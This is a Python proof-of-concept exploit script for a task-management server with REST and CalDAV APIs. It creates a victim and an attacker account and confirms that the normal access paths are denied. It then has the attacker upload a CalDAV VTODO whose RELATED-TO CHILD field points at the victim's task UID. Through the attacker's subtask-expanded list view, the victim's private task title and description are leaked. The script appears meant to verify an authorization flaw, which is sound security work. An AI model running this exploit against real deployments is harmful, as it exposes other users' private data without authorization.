import sys, json, uuid, base64, urllib.request, urllib.error

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://127.0.0.1:3456"
API = BASE + "/api/v1"

def req(method, url, body=None, token=None, basic=None, headers=None, raw=None):
    h = dict(headers or {})
    data = None
    if body is not None:
        data = json.dumps(body).encode(); h["Content-Type"] = "application/json"
    if raw is not None:
        data = raw.encode()
    if token: h["Authorization"] = "Bearer " + token
    if basic: h["Authorization"] = "Basic " + base64.b64encode(("%s:%s" % basic).encode()).decode()
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

def fail(msg):
    print("FAIL:", msg); print("PROOF: FAILED"); sys.exit(1)

def user(name):
    pw = "Passw0rd!" + name
    st, b = req("POST", API + "/register", {"username": name, "email": name + "@example.com", "password": pw})
    if st not in (200, 201): fail("register %s: %s %s" % (name, st, b))
    st, b = req("POST", API + "/login", {"username": name, "password": pw})
    if st != 200: fail("login %s: %s %s" % (name, st, b))
    tok = json.loads(b)["token"]
    st, b = req("PUT", API + "/user/settings/token/caldav", token=tok)
    if st not in (200, 201): fail("caldav token %s: %s %s" % (name, st, b))
    return tok, (name, json.loads(b)["token"])

sfx = uuid.uuid4().hex[:8]
alice_tok, alice_dav = user("alice" + sfx)
bob_tok, bob_dav = user("bob" + sfx)

# Victim: alice creates a private project and a secret task via the normal REST API
st, b = req("PUT", API + "/projects", {"title": "Alice private"}, token=alice_tok)
if st not in (200, 201): fail("alice project %s %s" % (st, b))
aproj = json.loads(b)["id"]
SECRET = "SECRET-" + uuid.uuid4().hex
st, b = req("PUT", API + "/projects/%d/tasks" % aproj, {"title": SECRET, "description": "salary 500k"}, token=alice_tok)
if st not in (200, 201): fail("alice task %s %s" % (st, b))
atask = json.loads(b)["id"]

# Alice's own CalDAV client syncs the project; the task UID is what clients see in hrefs.
st, b = req("PROPFIND", BASE + "/dav/projects/%d/" % aproj, basic=alice_dav, headers={"Depth": "1", "Content-Type": "application/xml"},
            raw='<?xml version="1.0"?><d:propfind xmlns:d="DAV:"><d:prop><d:getetag/></d:prop></d:propfind>')
import re
m = re.search(r"/dav/projects/%d/([^<\"/]+)\.ics" % aproj, b)
if not m: fail("could not find alice task uid in her own PROPFIND: %s %s" % (st, b[:500]))
victim_uid = m.group(1)
print("[*] alice task id=%d uid=%s (project %d)" % (atask, victim_uid, aproj))

# Attacker: bob, own project
st, b = req("PUT", API + "/projects", {"title": "Bob project"}, token=bob_tok)
bproj = json.loads(b)["id"]

# ---- Controls: bob is denied every normal way ----
st, b = req("GET", API + "/tasks/%d" % atask, token=bob_tok)
print("[control] REST GET alice task as bob:", st)
if st == 200 or SECRET in b: fail("control: bob can read via REST")
st, b = req("GET", BASE + "/dav/projects/%d/%s.ics" % (bproj, victim_uid), basic=bob_dav)
print("[control] CalDAV GET (advisory path, fixed) as bob:", st)
if SECRET in b: fail("control: advisory path not fixed")
st, b = req("GET", BASE + "/dav/projects/%d/%s.ics" % (aproj, victim_uid), basic=bob_dav)
print("[control] CalDAV GET via alice project as bob:", st)
if SECRET in b: fail("control: advisory path not fixed (2)")
st, b = req("PUT", API + "/projects/%d/tasks" % bproj, {"title": "bob rest task"}, token=bob_tok)
btask_rest = json.loads(b)["id"]
st, b = req("PUT", API + "/tasks/%d/relations" % btask_rest, {"other_task_id": atask, "relation_kind": "subtask"}, token=bob_tok)
print("[control] REST create relation to alice task as bob:", st)
if st in (200, 201): fail("control: REST relation creation allowed")

# find list view of bob's project
st, b = req("GET", API + "/projects/%d/views" % bproj, token=bob_tok)
views = json.loads(b)
view = [v for v in views if v.get("view_kind") in ("list", 0)][0]["id"]
st, b = req("GET", API + "/projects/%d/views/%d/tasks?expand=subtasks" % (bproj, view), token=bob_tok)
print("[control] bob list with expand=subtasks before attack:", st, "contains secret:", SECRET in b)
if SECRET in b: fail("control: secret already visible")

# ---- Gap: CalDAV PUT with RELATED-TO;RELTYPE=CHILD pointing to alice's UID ----
buid = "bob-" + uuid.uuid4().hex
vtodo = ("BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//x//y//EN\r\nBEGIN:VTODO\r\nUID:%s\r\n"
         "DTSTAMP:20260101T000000Z\r\nSUMMARY:bob parent\r\nRELATED-TO;RELTYPE=CHILD:%s\r\n"
         "END:VTODO\r\nEND:VCALENDAR\r\n") % (buid, victim_uid)
st, b = req("PUT", BASE + "/dav/projects/%d/%s.ics" % (bproj, buid), basic=bob_dav,
            headers={"Content-Type": "text/calendar"}, raw=vtodo)
print("[gap] CalDAV PUT with RELATED-TO victim uid:", st)

st, b = req("GET", API + "/projects/%d/views/%d/tasks?expand=subtasks" % (bproj, view), token=bob_tok)
print("[gap] bob list with expand=subtasks:", st)
if st == 200 and SECRET in b:
    for t in json.loads(b):
        if t.get("title") == SECRET:
            print("[gap] leaked task:", json.dumps({k: t.get(k) for k in ("id", "title", "description", "project_id")}))
    print("PROOF: OK"); sys.exit(0)
fail("secret not leaked: %s %s" % (st, b[:800]))
